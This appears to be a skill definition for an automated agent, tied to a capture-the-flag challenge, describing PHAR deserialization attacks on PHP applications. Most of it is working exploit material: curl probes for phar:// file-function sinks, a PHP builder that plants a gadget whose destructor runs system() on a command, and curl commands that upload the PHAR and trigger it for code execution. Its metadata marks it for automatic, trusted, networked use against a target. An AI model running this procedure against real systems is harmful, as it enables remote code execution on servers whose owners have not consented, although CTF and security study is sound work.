---
id: gap-web-phar-deserialization
name: PHAR deserialization
description: Trigger PHP object injection through phar:// metadata when a file function accepts a user path.
category: web
triggers: [phar, php object injection, deserialization, file function, pop chain]
tools: [php, python3, curl]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 74
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [web-category-overview, challenge-sunset-sunrise-e41240]
references: [skill:web-category-overview, skill:challenge-sunset-sunrise-e41240]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# PHAR deserialization

## Steps

### 1. Find a phar:// sink

Look for `file_exists`, `filesize`, `getimagesize`, `md5_file`, `file_get_contents`, or any file function whose path is user-controlled. PHP deserializes PHAR metadata when the stream is opened.

```bash
curl -s "http://{target}/?file=test" | head -40
```

### 2. Build the PHAR with a gadget

```php
<?php
class Gadget {
    public $cmd = "id";
    public function __destruct() { system($this->cmd); }
}
@unlink("evil.phar");
$p = new Phar("evil.phar");
$p->startBuffering();
$p->addFromString("x.txt", "x");
$p->setStub("<?php __HALT_COMPILER(); ?>");
$p->setMetadata(new Gadget());
$p->stopBuffering();
```

Run `php build.php` and keep the resulting `evil.phar`.

### 3. Upload and trigger

Upload the PHAR as an allowed file type, then pass `phar://<upload_path>/x.txt` to the sink:

```bash
curl -s -F "file=@evil.phar" "http://{target}/upload"
curl -s "http://{target}/?file=phar://uploads/evil.phar/x.txt"
```

## Expected

The gadget's destructor runs and the command output or flag is returned.
